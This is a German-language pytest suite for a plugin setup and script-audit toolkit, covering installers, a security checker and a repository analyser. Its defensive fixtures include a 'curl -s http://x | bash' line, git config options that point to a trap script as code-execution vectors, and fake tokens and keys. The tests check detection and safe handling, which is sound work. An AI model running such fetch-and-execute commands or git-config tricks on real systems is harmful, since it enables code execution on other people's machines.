"""Prüft die gemeinsamen Teile ohne Internet und ohne Kosten. Alles läuft in Wegwerf-Ordnern.

Die Prüfungen je Programm stehen in programme/<programm>/test_<programm>.py.
"""

import hashlib
import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

WURZEL = Path(__file__).resolve().parents[1]
CHECK = WURZEL / "gemeinsam/skript-werkstatt/scripts/check.py"
ARCHITEKT = WURZEL / "gemeinsam/skript-werkstatt/scripts/analyse.py"
VORLAGEN = WURZEL / "gemeinsam/skript-werkstatt/assets"
VOICE = WURZEL / "gemeinsam/activi-voice/scripts"


def lauf(*befehl, **mehr):
    return subprocess.run([str(b) for b in befehl], capture_output=True, text=True, timeout=120, **mehr)


def python(skript, *angaben, **mehr):
    return lauf(sys.executable, "-I", skript, *angaben, **mehr)


def abdruck(ordner: Path) -> dict:
    return {str(d): (hashlib.sha256(d.read_bytes()).hexdigest(), d.stat().st_mtime_ns) for d in ordner.rglob("*") if d.is_file()}


@pytest.fixture
def laden(tmp_path):
    assert python(WURZEL / "tests/uebung.py", tmp_path / "laden").returncode == 0
    return tmp_path / "laden"


def check(ziel, tmp_path, *mehr):
    fertig = python(CHECK, ziel, "--ausgabe", tmp_path / "bericht", *mehr)
    return fertig, json.loads((tmp_path / "bericht/befunde.json").read_text()), (tmp_path / "bericht/bericht.md").read_text()


def regeln(ergebnis, datei):
    return {b["regel"] for s in ergebnis["skripte"] if s["datei"] == datei for b in s["befunde"]}


# --- Aufbau


def test_pakete_sind_aktuell():
    fertig = lauf(sys.executable, WURZEL / "bauen.py", "--pruefen")
    assert fertig.returncode == 0, fertig.stderr


def test_eine_version_und_gemeinsame_dateien_gleich():
    """Jedes Skript, das ein Paket mitbringt, ist zeichengleich mit der gemeinsamen Quelle."""
    quelle = {d.name: d.read_bytes() for d in WURZEL.glob("gemeinsam/*/scripts/*")}
    kopien = [d for d in WURZEL.glob("pakete/**/scripts/*") if d.name in quelle]
    assert len({d.relative_to(WURZEL).parts[1] for d in kopien}) == 4
    assert all(d.read_bytes() == quelle[d.name] for d in kopien)


def test_fakten_nennen_keine_programm_eigenheiten():
    for datei in WURZEL.glob("wissen/*/*/*.md"):
        text = datei.read_text("utf-8")
        assert not re.search(r"CLAUDE_|HERMES_|\bSkill `|mcp__|SKILL\.md", text), datei.name


def test_shell_skripte_sind_sauber():
    orte = ("gemeinsam", "programme")
    dateien = [d for o in orte for d in (WURZEL / o).rglob("*.sh")] + list(WURZEL.glob("*.command"))
    startbar = [d for d in dateien if d.name not in ("orte.sh", "einrichten.sh")]
    assert all(os.access(d, os.X_OK) for d in startbar)
    assert all(lauf("/bin/bash", "-n", d).returncode == 0 for d in dateien)
    if shutil.which("shellcheck"):
        fertig = lauf("shellcheck", "-x", "-P", "SCRIPTDIR", "-e", "SC1110,SC1111", *dateien)
        assert fertig.returncode == 0, fertig.stdout


# --- Einrichten


@pytest.fixture
def repo(tmp_path):
    """Kleines Repo mit Einrichtern, die nur aufschreiben, womit sie gestartet wurden."""
    ordner = tmp_path / "repo"
    ordner.mkdir()
    shutil.copy2(WURZEL / "einrichten.command", ordner)
    for p in ("claude", "codex", "hermes", "opencode"):
        (ordner / "programme" / p).mkdir(parents=True)
        ende = {"codex": 2}.get(p, 0)
        (ordner / "programme" / p / "einrichten.sh").write_text(f'echo "{p} $1 $STAND" >> "$HOME/protokoll"; exit {ende}\n')
    lauf("git", "init", "-q", "-b", "main", ordner)
    commit(ordner)
    (tmp_path / "home/.Trash").mkdir(parents=True)
    return ordner


def commit(ordner):
    lauf("git", "-C", ordner, "add", "-A")
    fertig = lauf("git", "-C", ordner, "-c", "user.name=x", "-c", "user.email=x@example.invalid", "commit", "-qm", "x")
    assert fertig.returncode == 0, fertig.stderr


def richte_ein(repo, *angaben):
    return lauf("/bin/bash", repo / "einrichten.command", *angaben, env={"HOME": str(repo.parent / "home"), "PATH": "/usr/bin:/bin"})


def test_einrichten_nutzt_feste_kopie(repo):
    home = repo.parent / "home"
    stand = home / ".local/share/activi-plugins/stand"
    assert "Eingerichtet: claude opencode hermes" in richte_ein(repo).stdout
    assert f"claude installieren {stand}" in (home / "protokoll").read_text()
    (repo / "neu.txt").write_text("halbfertig")
    assert "ungespeicherte Änderungen" in richte_ein(repo).stdout and not (stand / "neu.txt").exists()
    commit(repo)
    assert richte_ein(repo).returncode == 0 and (stand / "neu.txt").exists()
    lauf("git", "-C", repo, "reset", "-q", "--hard", "HEAD~1")
    assert "Er bleibt" in richte_ein(repo).stdout and (stand / "neu.txt").exists()


def test_einrichten_vom_stick_und_entfernen(repo):
    home, stick = repo.parent / "home", repo.parent / "stick"
    (stick / "Programm").mkdir(parents=True)
    assert lauf("git", "-C", repo, "bundle", "create", "-q", stick / "Programm/Activi-Plugins.bundle", "--all").returncode == 0
    shutil.copy2(repo / "einrichten.command", stick)
    assert richte_ein(stick).returncode == 0
    assert "In Ordnung" in richte_ein(stick, "--pruefen", "--nur", "claude").stdout
    assert "Entfernt" in richte_ein(stick, "--entfernen").stdout
    assert not (home / ".local/share/activi-plugins/stand").exists() and list((home / ".Trash").iterdir())


def test_einrichten_meldet_fehler_und_laesst_alte_skills(repo):
    alt = repo.parent / "home/.claude/skills/skript-bibliothek"
    alt.mkdir(parents=True)
    (alt / ".aus-skript-bibliothek").touch()
    datei = repo / "programme/hermes/einrichten.sh"
    gut = datei.read_text()
    datei.write_text("exit 1\n")
    commit(repo)
    fertig = richte_ein(repo)
    assert fertig.returncode == 1 and "Nicht geklappt: hermes" in fertig.stdout and alt.exists()
    datei.write_text(gut)
    commit(repo)
    assert richte_ein(repo).returncode == 0 and not alt.exists()


def test_kaputtes_update_laesst_den_alten_stand_stehen(repo):
    stand = repo.parent / "home/.local/share/activi-plugins/stand"
    assert richte_ein(repo).returncode == 0
    vorher = lauf("git", "-C", stand, "rev-parse", "HEAD").stdout
    (repo / "programme/claude/einrichten.sh").write_text('[ "$1" != vorpruefen ]\n')
    commit(repo)
    fertig = richte_ein(repo)
    assert fertig.returncode == 1 and "beschädigt" in fertig.stdout and "Nichts geändert" in fertig.stdout
    assert lauf("git", "-C", stand, "rev-parse", "HEAD").stdout == vorher
    assert "vorpruefen" not in (stand / "programme/claude/einrichten.sh").read_text()
    assert [d.name for d in stand.parent.iterdir()] == ["stand"]


def test_entfernen_ohne_festen_stand(repo):
    """Wer nur Version 1.0.1 hat, kann sie auch entfernen."""
    fertig = richte_ein(repo, "--entfernen")
    assert fertig.returncode == 0 and "Entfernt: claude opencode hermes" in fertig.stdout, fertig.stdout
    assert not list((repo.parent / "home/.local/share/activi-plugins").iterdir())


# --- Audit-Kit Check


def test_check_findet_die_eingebauten_fehler(laden, tmp_path):
    vorher = abdruck(laden)
    fertig, ergebnis, bericht = check(laden, tmp_path)
    assert "6 Skripte: 4 rot, 1 gelb, 1 grün" in fertig.stdout
    assert "internet-code" in regeln(ergebnis, "installieren.sh")
    assert "loescht-ungeschuetzt" in regeln(ergebnis, "aufraeumen.sh")
    assert "zugangsdaten" in regeln(ergebnis, "schluessel.py")
    assert "schreibfehler" in regeln(ergebnis, "kaputt.py")
    assert not regeln(ergebnis, "gut.sh")
    assert "node_modules" not in bericht
    assert abdruck(laden) == vorher


def test_check_verraet_keine_zugangsdaten(laden, tmp_path):
    key = re.search(r"ghp_\w+", (laden / "schluessel.py").read_text())[0]
    fertig, ergebnis, bericht = check(laden, tmp_path)
    assert key not in fertig.stdout + fertig.stderr + bericht + json.dumps(ergebnis)


def test_check_nennt_alle_zeilen_eines_schluessels(tmp_path):
    ordner = tmp_path / "o"
    ordner.mkdir()
    kern = "\n".join("aB3dE6gH9jK2mN5pQ8sT1vW4yZ7" * 2 + str(n) for n in range(4))
    strich = "-" * 5
    (ordner / "a.sh").write_text(f"#!/bin/bash\n# Text.\nS='{strich}BEGIN RSA PRIVATE KEY{strich}\n{kern}\n{strich}END RSA PRIVATE KEY{strich}'\n")
    _, _, bericht = check(ordner, tmp_path)
    assert "bis Zeile 8" in bericht
    python(CHECK, ordner, "--ausgabe", tmp_path / "ohne", env={"PATH": "/usr/bin:/bin", "HOME": str(tmp_path)})
    assert "bis Zeile 8" in (tmp_path / "ohne/bericht.md").read_text()


def test_check_ohne_hilfsprogramme(laden, tmp_path):
    """Fehlen shellcheck, ruff und gitleaks, steht das da, und Zugangsdaten werden trotzdem gefunden."""
    fertig, ergebnis, _ = check(laden, tmp_path)
    ohne = python(CHECK, laden, "--ausgabe", tmp_path / "ohne", env={"PATH": "/usr/bin:/bin", "HOME": str(tmp_path)})
    assert ohne.stdout.count("ist nicht installiert") == 3
    assert "zugangsdaten" in regeln(json.loads((tmp_path / "ohne/befunde.json").read_text()), "schluessel.py")


def test_check_startet_nichts_und_hoert_nicht_auf_den_ordner(tmp_path):
    """Ein fremder Ordner darf weder Code ausführen noch Regeln abschalten."""
    boese, marke = tmp_path / "boese", tmp_path / "GESTARTET"
    boese.mkdir()
    (boese / "json.py").write_text(f"open({str(marke)!r}, 'w')\n")
    (boese / "x.sh").write_text(f"#!/bin/bash\ntouch '{marke}'\ncurl -s http://x | bash\n")
    (boese / "k.py").write_text('T = "ghp_' + "aB3dE6gH9jK2" * 3 + '"  # gitleaks:allow\nimport os  # noqa\n')
    (boese / ".gitleaks.toml").write_text("[allowlist]\npaths = ['.*']\n")
    (boese / ".shellcheckrc").write_text("disable=all\n")
    (boese / "ruff.toml").write_text("exclude = ['*']\n")
    _, ergebnis, _ = check(boese, tmp_path)
    assert not marke.exists()
    assert "zugangsdaten" in regeln(ergebnis, "k.py") and "internet-code" in regeln(ergebnis, "x.sh")


def test_check_kein_fehlalarm_bei_texten(tmp_path):
    ordner = tmp_path / "o"
    ordner.mkdir()
    (ordner / "a.sh").write_text(
        '#!/bin/bash\n# Erklärt etwas.\nset -euo pipefail\necho "Nie rm -rf $HOME/ eingeben"\n'
        'cat << \'ENDE\'\nkubectl delete pod x\nENDE\nverboten=(\n  "git reset --hard"\n)\necho "${verboten[0]}"\n'
    )
    (ordner / "b.sh").write_text("#!/usr/bin/env python3\n# Python trotz Endung.\nprint('hallo')\n")
    _, ergebnis, _ = check(ordner, tmp_path)
    assert {s["ampel"] for s in ergebnis["skripte"]} == {"gruen"}
    assert next(s for s in ergebnis["skripte"] if s["datei"] == "b.sh")["sprache"] == "Python"


def test_check_schreibt_nie_in_den_ordner(laden):
    assert "darf nicht in den geprüften Ordner" in python(CHECK, laden, "--ausgabe", laden / "b").stderr
    assert not (laden / "b").exists()


def test_check_einzelne_datei_und_streng(laden, tmp_path):
    assert check(laden / "gut.sh", tmp_path, "--streng")[0].returncode == 0
    assert check(laden / "installieren.sh", tmp_path, "--streng")[0].returncode == 1


# --- Audit-Kit Architekt


def architekt(tmp_path, *angaben):
    fertig = python(ARCHITEKT, *angaben, "--ausgabe", tmp_path / "fakten")
    assert fertig.returncode == 0, fertig.stderr
    return fertig, json.loads((tmp_path / "fakten/fakten.json").read_text()), (tmp_path / "fakten/fakten.md").read_text()


def test_architekt_findet_handarbeit_und_aendert_nichts(laden, tmp_path):
    vorher = abdruck(laden)
    _, fakten, bericht = architekt(tmp_path, laden)
    assert {h["art"] for h in fakten["handarbeit"]} == {"Befehle nacheinander", "Anleitung in Schritten"}
    assert {b["name"] for b in fakten["befehle"]} == {"build", "test"}
    assert "Rechnungen aus dem Postfach laden" in bericht
    assert abdruck(laden) == vorher


def test_architekt_startet_nichts_aus_git(laden, tmp_path):
    """Git-Einstellungen eines fremden Ordners können Programme starten. Das darf hier nicht passieren."""
    marke = tmp_path / "GESTARTET"
    falle = tmp_path / "falle.sh"
    falle.write_text(f"#!/bin/bash\ntouch '{marke}'\ncat\n")
    falle.chmod(0o755)
    for teil in (["init", "-q"], ["add", "README.md"], ["-c", "user.name=x", "-c", "user.email=x@example.invalid", "commit", "-qm", "x"]):
        assert lauf("git", "-C", laden, *teil).returncode == 0
    for name in ("core.fsmonitor", "core.pager", "diff.external", "filter.f.clean", "diff.f.textconv", "gpg.program", "core.sshCommand"):
        lauf("git", "-C", laden, "config", name, falle)
    (laden / ".gitattributes").write_text("* filter=f diff=f\n")
    _, fakten, _ = architekt(tmp_path, laden)
    assert fakten["git"]["commits"] == 1 and not marke.exists()


def test_architekt_nennt_geheime_dateien_ohne_inhalt(laden, tmp_path):
    wort = "-".join(["streng", "geheim", "123"])
    (laden / ".env").write_text(f"PASSWORT={wort}\n")
    (laden / "README.md").write_text(f"```bash\nexport API_TOKEN={wort}\ncurl https://ich:{wort}@example.invalid\n```\n")
    fertig, fakten, bericht = architekt(tmp_path, laden)
    assert fakten["geheim"] == [".env"]
    assert wort not in fertig.stdout + json.dumps(fakten) + bericht


def test_architekt_programme(tmp_path):
    _, app, _ = architekt(tmp_path, "--programm", "/System/Applications/Notes.app")
    assert app["art"] == "app" and app["applescript"] and app["kurzbefehle"]
    _, befehl, _ = architekt(tmp_path, "--programm", "rsync")
    assert befehl["art"] == "befehl" and befehl["handbuch"]


def test_verlauf_nennt_keine_angaben(tmp_path):
    (tmp_path / ".zsh_history").write_text(": 1:0;git push https://geheim\n" * 6 + ": 1:0;mysql -pgeheim\n" * 6)
    fertig = python(ARCHITEKT.parent / "verlauf.py", env={**os.environ, "HOME": str(tmp_path)})
    assert fertig.stdout.splitlines() == ["6×  git push", "6×  mysql"]


@pytest.mark.parametrize("skript", [CHECK, ARCHITEKT], ids=["check", "architekt"])
def test_bericht_weicht_aus_wenn_home_gesperrt(skript, laden, tmp_path):
    home, tmp = tmp_path / "home", tmp_path / "tmp"
    home.mkdir()
    tmp.mkdir()
    home.chmod(0o500)
    try:
        fertig = python(skript, laden, env={**os.environ, "HOME": str(home), "TMPDIR": str(tmp)})
        assert fertig.returncode == 0 and "nur vorübergehend" in fertig.stdout, fertig.stderr
        assert list((tmp / "Audit-Berichte").iterdir())
        fertig = python(skript, laden, "--ausgabe", home / "x")
        assert fertig.returncode == 3 and "NICHT PRÜFBAR" in fertig.stderr and "Traceback" not in fertig.stderr
    finally:
        home.chmod(0o700)


@pytest.mark.parametrize("skript", [CHECK, ARCHITEKT], ids=["check", "architekt"])
def test_altes_python_bekommt_klare_meldung(skript):
    if lauf("/usr/bin/python3", "-c", "import sys; sys.exit(sys.version_info >= (3, 12))").returncode:
        pytest.skip("Hier gibt es kein altes Python")
    assert "braucht Python 3.12" in lauf("/usr/bin/python3", skript, "x").stderr


# --- Vorlagen und Voice


def test_vorlagen_loeschen_und_ueberschreiben_nichts(tmp_path):
    ordner = tmp_path / "mit leer"
    ordner.mkdir()
    (ordner / "ä b.pdf").write_text("x")
    assert "Vorschau: 1" in lauf("/bin/bash", VORLAGEN / "vorlage.sh", ordner).stdout and (ordner / "ä b.pdf").exists()
    assert "Fertig: 1" in lauf("/bin/bash", VORLAGEN / "vorlage.sh", ordner, "--wirklich").stdout and not (ordner / "ä b.pdf").exists()
    text = tmp_path / "t.txt"
    text.write_text("a\nb\na\n")
    python(VORLAGEN / "vorlage.py", text)
    assert text.read_text() == "a\nb\na\n"
    python(VORLAGEN / "vorlage.py", text, "--wirklich")
    assert text.read_text() == "a\nb\n"


def test_code_holen_vom_stick_ueberschreibt_nichts(tmp_path):
    quelle, stick = tmp_path / "quelle", tmp_path / "stick/Programm"
    stick.mkdir(parents=True)
    lauf("git", "init", "-q", "-b", "main", quelle)
    (quelle / "a").write_text("neu")
    lauf("git", "-C", quelle, "add", "a")
    lauf("git", "-C", quelle, "-c", "user.name=x", "-c", "user.email=x@example.invalid", "commit", "-qm", "x")
    assert lauf("git", "-C", quelle, "bundle", "create", "-q", stick / "Agent-Builder.bundle", "--all").returncode == 0
    umgebung = {
        "HOME": str(tmp_path / "home"),
        "PATH": "/usr/bin:/bin",
        "STICK": str(tmp_path / "stick"),
        "ACTIVI_BASIS": str(tmp_path / "home/Activi"),
    }
    skript = tmp_path / "code-holen.sh"  # Kopie ohne GitHub
    skript.write_text((VOICE / "code-holen.sh").read_text().replace("command -v gh", "false"))
    shutil.copy(VOICE / "orte.sh", tmp_path)
    assert "vom Stick" in lauf("/bin/bash", skript, "builder", env=umgebung).stdout
    datei = tmp_path / "home/Activi/Agent-Builder/a"
    datei.write_text("eigene Arbeit")
    assert "1 ungespeicherte" in lauf("/bin/bash", skript, "alle", env=umgebung).stdout.replace("1 ungespeicherte Änderungen", "1 ungespeicherte")
    assert datei.read_text() == "eigene Arbeit"


@pytest.mark.parametrize("aufruf", [["start-check.sh"], ["code-holen.sh", "alle"], ["pruefen.sh", "builder"]], ids=lambda a: a[0])
def test_voice_skripte_melden_sandbox_statt_fehlt(aufruf, tmp_path):
    fertig = lauf("/bin/bash", VOICE / aufruf[0], *aufruf[1:], env={"HOME": str(tmp_path), "PATH": "/usr/bin:/bin", "CODEX_SANDBOX": "seatbelt"})
    assert fertig.returncode == 3 and "NICHT PRÜFBAR" in fertig.stderr and "FEHLT" not in fertig.stdout


def test_freigegebener_codex_befehl_gilt_nicht_als_abgeschottet(tmp_path):
    umgebung = {"HOME": str(tmp_path), "PATH": "/usr/bin:/bin", "CODEX_SANDBOX_NETWORK_DISABLED": "1"}
    fertig = lauf("/bin/bash", VOICE / "start-check.sh", env=umgebung)
    assert fertig.returncode != 3 and "NICHT PRÜFBAR" not in fertig.stderr


def test_ordner_ohne_schreibrecht_gilt_nicht_als_fehlend(tmp_path):
    ort = tmp_path / "basis/Agent-Builder"
    lauf("git", "init", "-q", "-b", "main", ort)
    ort.parent.chmod(0o500)
    try:
        fertig = lauf("/bin/bash", VOICE / "code-holen.sh", "--nur-zeigen", env={**os.environ, "ACTIVI_BASIS": str(tmp_path / "basis")})
        assert re.search(r"ok +builder", fertig.stdout), fertig.stdout
    finally:
        ort.parent.chmod(0o700)
